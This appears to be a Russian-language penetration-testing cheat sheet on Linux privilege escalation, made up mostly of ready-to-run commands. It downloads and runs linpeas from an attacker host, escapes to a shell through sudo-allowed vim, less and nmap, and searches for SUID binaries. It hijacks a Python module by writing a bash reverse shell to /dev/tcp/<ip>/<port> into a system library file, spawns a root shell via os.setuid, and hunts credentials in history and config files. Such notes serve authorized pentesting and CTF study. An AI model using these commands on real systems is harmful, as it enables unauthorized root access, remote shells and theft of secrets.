[← назад](README.md)

# Linux Privilege Escalation

## Автоматический энум
```bash
wget http://<attacker-ip>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

## Ручные проверки

sudo-права:
```bash
sudo -l
```
Если разрешён редактор/интерпретатор без ограничений — смотреть
[GTFOBins](https://gtfobins.github.io/) под конкретный бинарник. Примеры из
практики:
```bash
sudo vim
# внутри:
:!bash

sudo less /etc/profile
# !/bin/bash   (escape внутри pager'а)

nmap --interactive
# внутри:
!sh
```

SUID/SGID бинарники:
```bash
find / -perm -4000 -type f 2>/dev/null
find / -type f \( -perm -4000 -o -perm -2000 \) -exec ls -la {} + 2>/dev/null
```
Каждый найденный бинарник — проверять в GTFOBins на известный способ
эскалации через SUID.

## Перехват через перезаписываемые Python-модули/PATH
Если непривилегированный скрипт запускается от имени другого пользователя
через `sudo -u <user> python3 <script>` и в PATH можно подложить свой модуль
(например, `shutil.py`, который импортируется этим скриптом) —
подмена модуля даёт code execution от имени целевого юзера:
```bash
echo "import os;os.system(\"bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'\")" > /usr/lib/python3.8/shutil.py
```

## Python os.setuid (если процесс/бинарник даёт запуск python с root)
```python
import os
os.setuid(0)
os.system('whoami')
os.system('sh')
```

## Password/key hunting
```bash
cat ~/.bash_history
find / -name "*.txt" -o -name "*config*" 2>/dev/null | grep -vi proc
cat /etc/crontab; ls -la /etc/cron.d/
```
